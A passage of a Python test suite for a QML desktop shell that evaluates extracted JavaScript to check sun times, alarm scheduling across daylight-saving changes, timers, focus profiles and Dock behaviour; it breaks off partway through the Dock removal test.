#!/usr/bin/env python3
"""Tests of overlay/services, overlay/tools and the menu bar plugins: their parsing and decisions."""
import contextlib
import datetime
import importlib.util
import io
import itertools
import json
import math
import os
import re
import shutil
import signal
import stat
import subprocess
import sys
import tarfile
import tempfile
import time
import unittest
import urllib.parse
import zipfile
import zoneinfo
from pathlib import Path
from unittest import mock

REPO = Path(__file__).resolve().parents[2]
SERVICES = REPO / "overlay/services"
PLUGINS = REPO / "config/quickintosh/menubar.d/scripts"
HOUR = 3600000


def js(name, expression, tz="Europe/Madrid", folder=SERVICES):
    """The value of an expression evaluated after a QML library file."""
    source = (folder / name).read_text(encoding="utf-8").replace(".pragma library", "", 1)
    env = dict(os.environ, TZ=tz)
    if shutil.which("node"):
        command = ["node", "-e", f"{source}\nconsole.log(JSON.stringify({expression}))"]
    elif shutil.which("qjs"):
        command = ["qjs", "-e", f"{source}\nconsole.log(JSON.stringify({expression}))"]
    elif shutil.which("osascript"):
        command = ["osascript", "-l", "JavaScript", "-e", f"{source}\nJSON.stringify({expression})"]
    else:
        raise unittest.SkipTest("no JavaScript engine")
    done = subprocess.run(command, env=env, capture_output=True, text=True, timeout=30)
    if done.returncode:
        raise AssertionError(done.stderr)
    return json.loads(done.stdout)


def load(path, name):
    spec = importlib.util.spec_from_file_location(name, path)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def qml(path, *names):
    """Functions of a QML file, whose id is root, as JavaScript that puts them in an object of that name."""
    source, out = (REPO / "overlay" / path).read_text(encoding="utf-8"), []
    for name in names:
        at = re.search(rf"function {name}\([^)]*\)\s*{{", source)
        depth, end = 1, at.end()
        while depth:
            depth += {"{": 1, "}": -1}.get(source[end], 0)
            end += 1
        out.append(f"root.{name} = {source[at.start():end]};")
    return "\n".join(out)


def run_qml(code, expression):
    with tempfile.TemporaryDirectory() as folder:
        (Path(folder) / "x.js").write_text(code, encoding="utf-8")
        return js("x.js", expression, folder=Path(folder))


class SunTimes(unittest.TestCase):
    MADRID = "40.4,-3.6833"

    def next_at(self, now, place, tz="Europe/Madrid"):
        return js("SunTimes.js", f"(()=>{{const p=phase(new Date('{now}').getTime(),{place});return [p.night,new Date(p.next).toISOString()]}})()", tz)

    def close(self, iso, wanted, minutes=3):
        self.assertLessEqual(js("SunTimes.js", f"Math.abs(new Date('{iso}')-new Date('{wanted}'))/60000"), minutes, (iso, wanted))

    def test_madrid_in_winter_and_summer(self):
        # Almanac times: 8:35 and 17:52 CET, 6:45 and 21:48 CEST.
        for now, night, wanted in (("2026-12-23T03:00:00Z", True, "2026-12-23T07:35:00Z"),
                                   ("2026-12-23T12:00:00Z", False, "2026-12-23T16:52:00Z"),
                                   ("2026-06-21T03:00:00Z", True, "2026-06-21T04:45:00Z"),
                                   ("2026-06-21T12:00:00Z", False, "2026-06-21T19:48:00Z"),
                                   ("2026-06-21T22:30:00Z", True, "2026-06-22T04:45:00Z")):
            state, at = self.next_at(now, self.MADRID)
            self.assertEqual(state, night, now)
            self.close(at, wanted)

    def test_far_from_greenwich(self):
        # Auckland 2026-12-23: sunrise 5:58, sunset 20:39 NZDT (UTC+13).
        state, at = self.next_at("2026-12-22T20:00:00Z", "-36.8667,174.7667")
        self.assertFalse(state)
        self.close(at, "2026-12-23T07:39:00Z")
        state, at = self.next_at("2026-12-23T10:00:00Z", "-36.8667,174.7667")
        self.assertTrue(state)
        self.close(at, "2026-12-23T16:59:00Z")

    def test_polar_day_and_night(self):
        self.assertTrue(self.next_at("2026-12-23T12:00:00Z", "69.65,18.95")[0])
        self.assertFalse(self.next_at("2026-06-21T00:00:00Z", "69.65,18.95")[0])

    def test_the_next_switch_is_always_ahead(self):
        bad = js("SunTimes.js", """(()=>{const bad=[];for(const lon of [-179,-74,0,3,100,179])for(const lat of [-65,-30,0,45,65])
            for(let h=0;h<24*365;h+=7){const now=1767225600000+h*3600000,p=phase(now,lat,lon);if(!(p.next>now && p.next-now<26*3600000))bad.push([lat,lon,h,p])}
            return bad.slice(0,3)})()""")
        self.assertEqual(bad, [])

    def test_the_place_of_a_time_zone(self):
        table = json.dumps("# comment\nES\t+4024-00341\tEurope/Madrid\tSpain (mainland)\nUS\t+404251-0740023\tAmerica/New_York\tEastern\n")
        madrid = js("SunTimes.js", f"zonePlace({table},'/usr/share/zoneinfo/Europe/Madrid')")
        self.assertAlmostEqual(madrid["lat"], 40.4)
        self.assertAlmostEqual(madrid["lon"], -3.6833, 3)
        self.assertAlmostEqual(js("SunTimes.js", f"zonePlace({table},'America/New_York')")["lon"], -74.0064, 3)
        for zone in ("", "Nowhere/Town", "/etc/localtime"):
            self.assertIsNone(js("SunTimes.js", f"zonePlace({table},'{zone}')"))

    def test_the_weather_place(self):
        self.assertEqual(js("SunTimes.js", "parsePlace('40.4,-3.7')"), {"lat": 40.4, "lon": -3.7})
        for text in ("", "Madrid", "400,3"):
            self.assertIsNone(js("SunTimes.js", f"parsePlace('{text}')"))

    def test_without_a_place_it_goes_by_the_clock(self):
        self.assertEqual(js("SunTimes.js", "[6,7,18,19].map(h=>clockPhase(new Date(2026,11,23,h,30).getTime()).night)"), [True, False, False, True])
        self.assertEqual(js("SunTimes.js", "new Date(clockPhase(new Date(2026,11,23,23,0).getTime()).next).toString().slice(0,21)"), "Thu Dec 24 2026 07:00")


class AlarmSchedule(unittest.TestCase):
    def test_a_time_with_twelve_hours(self):
        texts = ["7:30 PM", "7:30pm", "12 am", "12:05 PM", "7 p. m.", "7:30 a.m.", "19:30 pm", "0:10 am", "7 x"]
        self.assertEqual(js("AlarmSchedule.js", f"{json.dumps(texts)}.map(parseTime)"),
                         [[19, 30], [19, 30], [0, 0], [12, 5], [19, 0], [7, 30], None, None, None])
        self.assertEqual(js("AlarmSchedule.js", "[[0,5],[7,30],[12,0],[23,59]].map(t => [timeText(t[0],t[1],true),timeText(t[0],t[1],false)])"),
                         [["12:05 AM", "00:05"], ["7:30 AM", "07:30"], ["12:00 PM", "12:00"], ["11:59 PM", "23:59"]])
        # What the field shows can be typed again, and fits in it.
        self.assertTrue(js("AlarmSchedule.js", "[true,false].every(half => Array.from({length:1440},(_,n)=>[Math.floor(n/60),n%60]).every(t => String(parseTime(timeText(t[0],t[1],half)))===String(t)))"))
        field = (REPO / "overlay/ui/topbar/statusarea/controlcenter/AlarmControls.qml").read_text(encoding="utf-8")
        whole = re.search(r"finish\((/.*?/i)\.test\(text\)", field)[1]
        self.assertEqual(run_qml("", f"['7:30 PM', '19:30', '7:30 p. m.', '7', '7 PM', '7:3'].map(t => {whole}.test(t))"), [True] * 3 + [False] * 3)
        self.assertGreaterEqual(int(re.search(r"maximumLength: (\d+)", field)[1]), len("12:30 p. m."))

    def test_a_typed_time(self):
        texts = ["7:30", "07.30", "730", "2359", "7", " 6 05 ", "24:00", "7:60", "", "x", "7:3"]
        self.assertEqual(js("AlarmSchedule.js", f"{json.dumps(texts)}.map(parseTime)"),
                         [[7, 30], [7, 30], [7, 30], [23, 59], [7, 0], [6, 5], None, None, None, None, None])

    def due(self, last_ago, alarm=None):
        alarm = alarm or {"id": "a", "enabled": True, "hour": 7, "minute": 0, "repeatDays": []}
        return js("AlarmSchedule.js", f"(()=>{{const now=new Date(2026,11,23,7,3,20).getTime();return due([{json.dumps(alarm)}],{last_ago} < 0 ? -1:Math.floor(now/60000)-({last_ago}),now).map(a=>a.id)}})()")

    def test_minutes_skipped_by_sleep_are_caught_up(self):
        self.assertEqual(self.due(4), ["a"])  # last looked at 6:59
        self.assertEqual(self.due(3), [])     # 7:00 was already looked at
        self.assertEqual(self.due(500), ["a"])
        self.assertEqual(self.due(-1), [])    # first look: this minute only

    def test_an_alarm_long_gone_stays_silent(self):
        self.assertEqual(self.due(500, {"id": "a", "enabled": True, "hour": 6, "minute": 40}), [])

    def test_days_and_the_switch_count(self):
        wednesday = {"id": "a", "enabled": True, "hour": 7, "minute": 0, "repeatDays": [3]}
        self.assertEqual(self.due(4, wednesday), ["a"])
        self.assertEqual(self.due(4, dict(wednesday, repeatDays=[4])), [])
        self.assertEqual(self.due(4, dict(wednesday, enabled=False)), [])

    def on(self, now, hour, minute, asleep=1, tz="Europe/Madrid", **more):
        """Whether an alarm rings at a moment, last looked at some minutes ago."""
        alarm = {"id": "a", "enabled": True, "hour": hour, "minute": minute, "repeatDays": [], **more}
        return js("AlarmSchedule.js", f"(()=>{{const now=Date.parse('{now}');return due([{json.dumps(alarm)}],Math.floor(now/60000)-{asleep},now).length}})()", tz)

    def test_the_nights_when_the_clocks_change(self):
        # Madrid, 2026-10-25: 2:30 comes twice, at 0:30 and 1:30 UTC.
        self.assertEqual([self.on(f"2026-10-25T0{h}:30:10Z", 2, 30) for h in (0, 1)], [1, 0])
        # 2027-03-28: after 1:59 comes 3:00, and there is no 2:30.
        self.assertEqual([self.on(f"2027-03-28T{t}:10Z", 2, 30) for t in ("00:30", "01:00", "01:30")], [0, 0, 1])

    def test_a_night_without_midnight(self):
        # Santiago, Sunday 2027-09-05: 23:59 is followed by 1:00 (UTC-3).
        self.assertEqual(self.on("2027-09-05T10:00:10Z", 7, 0, repeatDays=[0], tz="America/Santiago"), 1)
        self.assertEqual(self.on("2027-09-05T04:30:10Z", 0, 30, repeatDays=[0], tz="America/Santiago"), 1)

    def test_a_snooze_goes_by_its_minute(self):
        at = 1792892100 // 60  # 2026-10-25, the second 2:35 of the night in Madrid
        self.assertEqual([self.on(f"2026-10-25T0{h}:35:10Z", 2, 35, at=at + 60 * back) for h, back in ((0, 0), (1, 0), (1, -60))], [0, 1, 0])

    def test_an_alarm_just_before_midnight(self):
        self.assertEqual(self.on("2026-12-23T23:02:10Z", 23, 58, 6), 1)  # a Wednesday, seen on Thursday
        self.assertEqual(self.on("2026-12-23T23:02:10Z", 23, 58, 6, repeatDays=[3]), 1)
        self.assertEqual(self.on("2026-12-23T23:02:10Z", 23, 58, 6, repeatDays=[4]), 0)

    def test_the_timer_wakes_just_after_the_minute(self):
        self.assertEqual(js("AlarmSchedule.js", "[untilNextMinute(120000),untilNextMinute(179999)]"), [60050, 51])


class SeveralAlarms(unittest.TestCase):
    CODE = """const I18n = {tr: t => t}; let due = []; const Schedule = {due: () => due}, _alarmSoundProc = {running: false}, alarmAdapter = {};
const root = {_begun: true, alarms: ["a", "b", "c"].map(id => ({id, enabled: true})), firingAlarmId: "", _waiting: [], _rings: 0,
    addAlarm() {}};
%s
for (const f of ["_ring", "_ringNext"]) if (!root[f]) throw f;
const ring = ids => { due = root.alarms.filter(a => ids.includes(a.id)); root._checkAlarms(); };
const seen = [], stop = f => { seen.push(root.firingAlarmId); root[f](root.firingAlarmId); };
"""

    def run_it(self, steps):
        return run_qml(self.CODE % qml("services/AlarmState.qml", "removeAlarm", "_dropFiredSnooze", "setAlarmEnabled", "_ring", "_ringNext",
                                       "dismissFiringAlarm", "snoozeFiringAlarm", "_checkAlarms"), f"(() => {{{steps}; return [seen, root.firingAlarmId]}})()")

    def test_each_rings(self):
        self.assertEqual(self.run_it('ring(["a", "b", "c"]); stop("dismissFiringAlarm"); stop("snoozeFiringAlarm"); stop("removeAlarm")'), [["a", "b", "c"], ""])

    def test_one_switched_off_or_long_past_does_not_ring(self):
        self.assertEqual(self.run_it('ring(["a", "b", "c"]); root.setAlarmEnabled("b", false); stop("dismissFiringAlarm")'), [["a"], "c"])
        self.assertEqual(self.run_it('ring(["a", "b"]); const now = Date.now(); Date.now = () => now + 4e6; stop("dismissFiringAlarm")'), [["a"], ""])

    def test_one_nobody_stopped_does_not_hold_the_next(self):
        self.assertEqual(self.run_it('ring(["a"]); ring(["b"]); stop("dismissFiringAlarm")'), [["b"], ""])

    def test_a_deleted_one_does_not_ring(self):
        self.assertEqual(self.run_it('ring(["a", "b", "c"]); root.removeAlarm("b"); stop("dismissFiringAlarm"); stop("dismissFiringAlarm")'), [["a", "c"], ""])


class AfterARestart(unittest.TestCase):
    """What was due, or ringing, while the shell was not there."""
    def alarm(self, now, checked, hour=7, minute=0, **alarm):
        code = "const Schedule = (() => {" + (SERVICES / "AlarmSchedule.js").read_text(encoding="utf-8").replace(".pragma library", "") + "\nreturn {due}})();\n" \
            + f"const at = new Date('{now}').getTime(); Date.now = () => at;\nconst rung = [], alarmAdapter = {{checked: new Date('{checked}').getTime() / 60000}};\n" \
            + f"const root = {{alarms: [{json.dumps(dict({'id': 'a', 'enabled': True, 'hour': hour, 'minute': minute}, **alarm))}], _begun: false, _waiting: [], _lastCheckedMinute: -1, setAlarmEnabled() {{}}, _ring(id) {{ rung.push(id) }}}};\n" \
            + qml("services/AlarmState.qml", "_begin", "_checkAlarms")
        return run_qml(code, "(root._checkAlarms(), root._begin(), root._begin(), rung.length)")

    def test_an_alarm_of_a_moment_ago(self):
        yesterday = "2026-12-22T19:00:00"
        self.assertEqual([self.alarm(*args) for args in (("2026-12-23T07:00:20", yesterday), ("2026-12-23T07:04:00", yesterday), ("2026-12-23T07:30:00", yesterday),
                                                         ("2026-12-23T07:04:00", "2026-12-23T07:00:00"), ("2026-12-23T07:04:00", "2026-12-23T07:02:00"), ("2026-12-23T07:00:20", "1970-01-01T00:00:00Z"))],
                         [1, 1, 0, 0, 0, 1])

    def timer(self, **was):
        code = "const now = 1e12; Date.now = () => now; const _timerSoundProc = {running: false};\nconst root = {_restored: false, running: false, firing: false, totalMs: 0, endsAtMs: 0, remainingAtPauseMs: 0};\n" \
            + qml("services/TimerState.qml", "_restore")
        return run_qml(code, f"(root._restore({json.dumps(json.dumps(was) if was else '')}), [root._restored, root.running, root.firing, root.totalMs, root.remainingAtPauseMs, _timerSoundProc.running])")

    def test_the_timer(self):
        end = 10**12
        self.assertEqual(self.timer(), [True, False, False, 0, 0, False])
        self.assertEqual(self.timer(total=9, left=9, ends=end + 5, running=True, firing=False), [True, True, False, 9, 9, False])
        self.assertEqual(self.timer(total=9, left=4, ends=end - 5, running=False, firing=False), [True, False, False, 9, 4, False])
        self.assertEqual(self.timer(total=9, left=9, ends=end - 5, running=True, firing=False), [True, False, True, 9, 9, True])
        self.assertEqual(self.timer(total=9, left=9, ends=end - 4000000, running=True, firing=False), [True, False, False, 0, 0, False])

    def test_reminders(self):
        hour = 3600000
        items = [dict(id=1, title="late", at=-2 * hour), dict(id=2, title="yesterday", at=-13 * hour), dict(id=3, title="rang", at=-hour, fired=True),
                 dict(id=4, title="rang yesterday", at=-14 * hour, fired=True), dict(id=6, title="later", at=hour)]
        code = "const now = 1e12; Date.now = () => now; const said = [], due = [], Native = {I18n: {tr: t => t, date: () => 'D'}, ShellConfig: {timeFormat: 'HH:mm'}}, Quickshell = {execDetached: c => said.push(c[4])};\n" \
            + f"const root = {{ringing: null, queue: [], persist() {{}}, due: r => due.push(r.title), items: {json.dumps(items)}.map(r => Object.assign(r, {{at: now + r.at}}))}};\n" \
            + qml("rosa/services/Reminders.qml", "check", "ring", "nextRing", "finish", "finishRing")
        self.assertEqual(run_qml(code, "(root.check(true), root.finishRing(), root.check(true), [due, said, root.ringing])"),
                         [["late"], ["yesterday · D"], None])


class IslandNotes(unittest.TestCase):
    def test_a_note_that_is_only_looked_at(self):
        source = (REPO / "overlay/island-shelf/ShelfNotes.qml").read_text(encoding="utf-8")
        code = """const saved = [], formatting = {resetDocument() {}, clearTypingStyle() {}}, autoSave = {restart() {}};
const root = {plainNote: false, loading: false, shown: '', editing: true, selectedId: 'n', selected: null};
// Rich text: a single line break is a space.
const editor = {get text() { return this.is }, set text(t) { this.is = root.plainNote ? t : t.replace(/([^\\n])\\n(?!\\n)/g, '$1 ') + '\\n\\n'; }};
const NotesState = {addNote() {}, updateNote: (id, text) => saved.push(text)};
"""
        def body(name):
            text = qml("island-shelf/ShelfNotes.qml", name)
            return re.sub(r"(?<![\w.'])(plainNote|loading|shown|editing|selectedId|selected)\b", r"root.\1", text)
        code += "\n".join(body(name) for name in ("sameText", "edited", "show", "saveDraft")) + "\nconst {sameText} = root;\n"
        self.assertIn("onTextChanged:root.edited()", source)
        self.assertEqual(run_qml(code, "['milk\\neggs', 'one\\n\\ntwo'].map(text => { root.selected = {text}; root.show(text); root.saveDraft(); return [root.plainNote, editor.text.trim()] }).concat([saved.length, (editor.is += '!', root.saveDraft(), saved)])"),
                         [[True, "milk\neggs"], [False, "one\n\ntwo"], 0, ["one\n\ntwo\n\n!"]])


class TimersAfterARestart(unittest.TestCase):
    def test_what_ended_meanwhile(self):
        code = """const now = Date.now(), min = 60000, fired = [];
const row = (id, ends, running = true, left = 0) => ({id, label: "t" + id, total: 60, endsAt: now + ends * min, left, running});
const adapter = {live: JSON.stringify([row(1, -5), row(2, 5), row(3, -90), row(4, -5, false, 30), row(5, -5, false, 0)])};
const Prefs = {loaded: false};
const root = {seq: 0, localItems: [], fire: t => { fired.push(t.id); t.ringing = true }, commit() {}};
""" + qml("rosa/services/Timers.qml", "restore", "pulse")
        self.assertEqual(run_qml(code, "(() => { root.restore(); root.pulse(); const early = fired.slice(); Prefs.loaded = true; root.pulse(); root.pulse(); "
                                       "return [root.localItems.map(t => t.id), early, fired] })()"), [[1, 2, 4], [], [1]])

    def ring(self, steps, prefs="", away=0, after=""):
        """A timer rings, `steps` happen, the shell comes back `away` seconds later: what is left, the sounds and the commands run."""
        code = f"""let time = 1e12; const sounds = [], run = [], Date = {{now: () => time}};
const adapter = {{live: ""}}, view = {{writeAdapter() {{}}}};
const Prefs = Object.assign({{loaded: true, timerSound: "bell", timerLoop: true, timerRingSec: 120, timerNotify: true, timerCommand: "x"}}, {{{prefs}}});
const Sfx = {{timerAlarmLoop: s => sounds.push(s), timerAlarm: s => sounds.push("once"), stop() {{}}}};
const Quickshell = {{execDetached: c => run.push(c[0])}}, I18n = {{t: s => s}}, Native = {{AlarmState: {{}}}};
const root = {{seq: 1, localItems: [], restoredAt: 0, human: s => s, left: t => t.left, get items() {{ return root.localItems }}}};
""" + qml("rosa/services/Timers.qml", "start", "find", "pulse", "fire", "silence", "hush", "cancel", "dismiss", "snooze", "commit", "persist", "restore")
        return run_qml(code, f"(() => {{ root.start(5, 'Pasta'); time += 5000; root.pulse(); {steps}; root.localItems = []; sounds.length = run.length = 0; "
                             f"time += {away * 1000}; root.restore(); {after}; root.pulse(); root.pulse(); return [root.localItems.map(t => t.label + t.ringing), sounds, run, root.seq] }})()")

    def test_one_that_was_ringing_rings_on(self):
        # No second notification and no second command.
        self.assertEqual(self.ring("", away=10), [["Pastatrue"], ["bell"], [], 2])
        # The time it may ring goes on while the shell is away.
        self.assertEqual(self.ring("time += 60000", away=70), [[], [], [], 2])
        self.assertEqual(self.ring("", "timerRingSec: 0", away=600), [["Pastatrue"], ["bell"], [], 2])
        self.assertEqual(self.ring("", "timerRingSec: 0", away=4000), [[], [], [], 2])

    def test_snoozed_before_it_rang_on(self):
        # Two sounds at once, of which only one could be stopped.
        self.assertEqual(self.ring("", away=1, after="root.snooze(1, 5); time += 5000"), [["Pastatrue"], ["bell"], ["notify-send", "sh"], 2])

    def test_what_was_silenced_or_dismissed_stays_so(self):
        self.assertEqual(self.ring("root.hush()"), [["Pastatrue"], [], [], 2])
        self.assertEqual(self.ring("", "timerLoop: false"), [["Pastatrue"], [], [], 2])
        self.assertEqual(self.ring("root.dismiss(1)"), [[], [], [], 2])


    def nudge(self, state, seconds):
        code = "let now = 1000000; const Date = {now: () => now}, root = {}, Native = {TimerState: Object.assign({firing: false, start(ms) { this.started = ms }}, " + state + ")};\n" + qml("rosa/services/Timers.qml", "nudge")
        return run_qml(code, f"(() => {{ root.nudge('quickintosh', {seconds}); const t = Native.TimerState; return [t.running, t.totalMs, t.remainingAtPauseMs, t.endsAtMs, t.started || 0] }})()")

    def test_a_minute_more(self):
        self.assertEqual(self.nudge("{running: false, totalMs: 60000, remainingMs: 20000, remainingAtPauseMs: 20000, endsAtMs: 5}", 60), [False, 120000, 80000, 5, 0], "a paused timer stays paused")
        self.assertEqual(self.nudge("{running: true, totalMs: 60000, remainingMs: 20000, remainingAtPauseMs: 60000, endsAtMs: 1020000}", 60), [True, 120000, 80000, 1080000, 0])
        self.assertEqual(self.nudge("{running: false, firing: true, totalMs: 60000, remainingMs: 0, remainingAtPauseMs: 60000, endsAtMs: 0}", 60)[-1], 60000)


class FirstStart(unittest.TestCase):
    """Settings files that are not there yet, nor their folder: nothing can watch them before the shell has written them."""
    # Quickshell forgets an operation when the handler of its end has run, also one that began in there: it never says "saved" for that.
    VIEW = """const FileViewError = {FileNotFound: 1}, log = [], later = [];
let inside = false;
const write = () => { if (BLOCKS) saved(); else if (!inside) later.push(() => saved()) };
const soon = {restart() { later.push(write) }}, Qt = {callLater(what) { later.push(what) }};
const scope = {created: false, writeAdapter: write, get watchChanges() { return true }, set watchChanges(on) { log.push(on) },
  save: soon, writeTimer: soon, root: {folderMade() {}, save: soon.restart}};
scope.file = scope.view = scope;
with (scope) { var failed = FAILED, saved = () => { SAVED } }
const start = error => { inside = true; failed(error); inside = false; while (later.length) later.shift()(); return log.length };"""

    def test_settings_are_watched_once_their_file_exists(self):
        for name in ("services/SettingsPreferences", "services/PrivacyPreferences", "services/WidgetState", "rosa/services/IslandConfig", "rosa/services/Prefs"):
            source = (REPO / f"overlay/{name}.qml").read_text(encoding="utf-8")
            start = re.search(r"onLoadFailed: *(?=(?:function *\(error\)|\(?error\)? *=>) *{)", source).end()
            depth, end = 1, source.index("{", start) + 1
            while depth:
                depth += {"{": 1, "}": -1}.get(source[end], 0)
                end += 1
            code = self.VIEW.replace("BLOCKS", "true" if re.search(r"blockWrites: *true", source) else "false") \
                .replace("FAILED", source[start:end]).replace("SAVED", re.search(r"onSaved: *(if ?\(created\).*)", source)[1])
            self.assertEqual(run_qml(code, "[start(2), start(1), start(2), log]"), [0, 2, 2, [False, True]], name)


class NewWidgets(unittest.TestCase):
    def test_live_lyrics_tell_what_they_wait_for(self):
        code = """let saved = []; const root = {areaWidth: 1920, areaHeight: 1000, hasWidget: () => false, listOf: () => [], setList: (zone, list) => saved = list, recordOrigin() {},
  freeSlot: () => ({x: 7, y: 0}), snap: () => ({x: 7, y: 0}), desktopSize: () => ({w: 320, h: 153}), collides: () => false};
""" + qml("services/WidgetState.qml", "fresh", "addWidget", "addWidgetAt")
        for call in ("addWidget('desktop', 'KIND', 'm')", "addWidget('notifCenter', 'KIND', 'm')", "addWidgetAt('desktop', 'KIND', 'm', 'line', 7, 0)"):
            added = [run_qml(code, f"(root.{call.replace('KIND', kind)}, saved.map(w => [w.type, w.lyricsHideUnavailable]))") for kind in ("lyricssticker", "timer")]
            self.assertEqual(added, [[["lyricssticker", False]], [["timer", None]]], call)


class FocusProfiles(unittest.TestCase):
    def test_an_app_that_turns_it_on(self):
        chosen = "firefox.desktop\norg.gnome.Nautilus.desktop, Code"
        ask = lambda *names: js("FocusPolicy.js", f"runs({json.dumps(chosen)}, {json.dumps(names)})")
        self.assertEqual([ask("firefox", ""), ask("Org.Gnome.Nautilus"), ask("code-oss", "code.desktop"), ask("kitty", "kitty"), ask("", ""), ask("fire")],
                         [True, True, True, False, False, False])
        self.assertIn("Policy.runs(p.triggerApps,[activeApp,activeEntry])", (SERVICES / "FocusState.qml").read_text(encoding="utf-8"))

    """services/FocusState.qml: a profile open in Settings while a schedule has chosen another."""
    CODE = """const root = {}, ShellConfig = {ready: true, options: {session: {focus: false}}}, SettingsPreferences = {ready: true, locked: false};
let on = 'work', activeApp = '', activeEntry = '';
const Policy = {scheduled: p => p.id === on, runs: () => false};
const scope = {primary: true, restored: true, editedId: '', automation: '', suppressed: false, lastWanted: '', owned: false, changing: false, sharing: false,
  prefs: {activeId: 'dnd', profileVersion: 1, autoDndSharing: true, profiles: ['dnd', 'work', 'sleep'].map(id => ({id, end: '07:00'}))},
  get profiles() { return this.prefs.profiles },
  get profile() { return this.profiles.find(p => p.id === this.prefs.activeId) || this.profiles[0] },
  get edited() { return this.profiles.find(p => p.id === this.editedId) || this.profile },
  get chosen() { return CHOSEN }};
const ends = () => scope.profiles.map(p => p.end).join();
with (scope) { FUNCTIONS }
const {select, edit, remove, tick} = root;"""

    def ask(self, steps):
        source = (REPO / "overlay/services/FocusState.qml").read_text(encoding="utf-8")
        chosen = re.sub(r"(?<!')\b(automation|suppressed)\b", r"this.\1", re.search(r"readonly property bool chosen:(.*)", source)[1])
        code = self.CODE.replace("CHOSEN", chosen).replace("FUNCTIONS", qml("services/FocusState.qml", "select", "edit", "remove", "tick"))
        return run_qml(code, f"(() => {{ {steps} }})()")

    def test_another_one_can_be_edited(self):
        self.assertEqual(self.ask("tick(); select('sleep'); tick(); edit('end', '06:30'); tick(); edit('end', '06:45'); tick(); return [ends(), scope.prefs.activeId]"),
                         ["07:00,07:00,06:45", "work"])

    def test_choosing_one_puts_it_in_force_when_nothing_else_does(self):
        self.assertEqual(self.ask("on = ''; tick(); select('sleep'); const free = scope.prefs.activeId; on = 'work'; tick(); select('dnd'); const held = scope.prefs.activeId; "
                                  "scope.suppressed = true; select('dnd'); return [free, held, scope.prefs.activeId]"), ["sleep", "work", "dnd"])

    def test_settings_does_not_turn_it_on(self):
        """The Settings app is another process: it does not know what was turned off by hand."""
        self.assertEqual(self.ask("scope.primary = false; tick(); const free = [ShellConfig.options.session.focus, scope.prefs.activeId]; ShellConfig.options.session.focus = true; scope.prefs.activeId = 'work'; "
                                  "select('sleep'); const held = scope.prefs.activeId; on = ''; tick(); return free.concat(held, scope.prefs.activeId, ShellConfig.options.session.focus)"),
                         [False, "dnd", "work", "sleep", True])

    def test_the_edited_one_is_removed(self):
        self.assertEqual(self.ask("tick(); select('sleep'); remove(); const first = [scope.profiles.map(p => p.id).join(), scope.prefs.activeId]; on = ''; tick(); remove(); "
                                  "return first.concat(scope.profiles.map(p => p.id).join(), scope.prefs.activeId)"), ["dnd,work", "work", "dnd", "dnd"])


class SettingsByKeyboard(unittest.TestCase):
    def test_what_is_clicked_can_be_reached(self):
        for name, wanted in (("ui/settings/pages/BluetoothPage.qml", 1), ("ui/settings/pages/WifiPage.qml", 2), ("ui/settings/pages/SpotlightPage.qml", 2),
                             ("ui/settings/pages/LockScreenPage.qml", 1), ("settingsapp/ActivityPage.qml", 1)):
            text = (REPO / "overlay" / name).read_text(encoding="utf-8")
            self.assertGreaterEqual(len(re.findall(r"\bKeyTarget ?{", text)), wanted, name)

    def test_a_row_comes_before_its_buttons(self):
        for name, row, button in (("Bluetooth", "name: _dr.dev ?", 'text: I18n.tr("Options…")'), ("Wifi", "name: _nr.net ?", 'name: I18n.tr("Joindre")')):
            text = (REPO / f"overlay/ui/settings/pages/{name}Page.qml").read_text(encoding="utf-8")
            self.assertLess(text.index(row), text.index(button), name)

    def test_return_held_down_joins_with_no_empty_password(self):
        text = (REPO / "overlay/ui/settings/pages/WifiPage.qml").read_text(encoding="utf-8")
        self.assertIn('onAccepted: if (text !== "") join()', text)
        self.assertEqual(text.count("_pwField.join()"), 2, "the button still tries with what is saved")


class NightShiftHours(unittest.TestCase):
    def test_a_restart_does_not_undo_what_was_switched_by_hand(self):
        code = "let session = {nightSchedule: true, nightShiftSchedule: 'off', nightFrom: '21:00', nightTo: '07:00', nightHoursApplied: ''};\n" \
            + "const ShellConfig = {ready: true, options: {session}}, NightShift = {available: true, enabled: false}, AmbientDisplay = {ready: true}, enabled = true, root = {};\n" \
            + qml("services/NightShift.qml", "scheduledAt").replace("root.", "NightShift.", 1) + qml("settingsapp/SettingsRuntime.qml", "minutes", "updateNight") \
            + "const minutes = root.minutes, at = hour => { root.updateNight(hour * 60); return NightShift.enabled };\n"
        # Everything a restart keeps is in the session: that updateNight has no memory of its own is the point.
        self.assertEqual(run_qml(code, "[at(20), at(21), (NightShift.enabled = false, at(22)), at(23), at(7), (session.nightFrom = '06:00', at(7)), "
                                       "(session.nightTo = '09:00', at(8)), (session.nightSchedule = false, at(12), session.nightHoursApplied)]"),
                         [False, True, False, False, False, False, True, ""])
        self.assertEqual(run_qml(code, "[(AmbientDisplay.ready = false, at(22)), session.nightHoursApplied, (AmbientDisplay.ready = true, at(22))]"), [False, "", True])


class DockStackRemoval(unittest.TestCase):
    """Remove from Dock takes away the item that was clicked, however its stack or menu was opened."""
    def test_what_was_clicked_goes(self):
        source = (REPO / "overlay/tahoedock/TahoeDockSurface.qml").read_text(encoding="utf-8")
        handler = lambda name: re.search(rf"\n  {name}:(.*)", source)[1]
        # Every place that shows a stack or its menu for an item of the Dock says which item.
        self.assertEqual(len(re.findall(r"(?<![\w.])folder=", source)), len(re.findall(r"(?<![\w.])folder=stackRoot=", source)))
        steps = "openStack(p('Downloads')); sub(p('Downloads/Sub')); remove()", "openStack(p('Downloads')); rightClick(p('Work')); remove()", "rightClick('recent'); remove()", "openStack('trash'); rightClick(p('Downloads')); remove()", \
            "openStack(p('Downloads')); sub(p('Work')); root.stackOpen = true; openStack(p('Work')); remove()"
        code = "const log = [], p = name => '/home/me/' + name, DesktopFiles = {downloads: '/home/me/Downloads'}, Quickshell = {env: () => '/home/me'}, Qt = {point: () => 0}, DockDrag = {stackDragging: false};\n" \
            + "const options = {set showTrash(v) { log.push('trash') }, set showRecentFiles(v) { log.push('recent') }, set showDownloads(v) { log.push('downloads') }}, controller = {unpinFile: path => log.push(path)};\n" \
            + "const scope = {folder: '', stackRoot: '', stackOpen: false, stackMenuOnly: false, stackDropMode: false, stackTitle: '', stackPoint: 0, frozenZoomIndex: 0, hoveredIndex: 0, stackPending: false, send() {}, preference() {}}, root = scope;\n" \
            + "with (scope) { " + qml("tahoedock/TahoeDockSurface.qml", "openStack") + "\nvar remove = () => " + handler("onRemoveRequested") + ", sub = " + handler("onFolderRequested") \
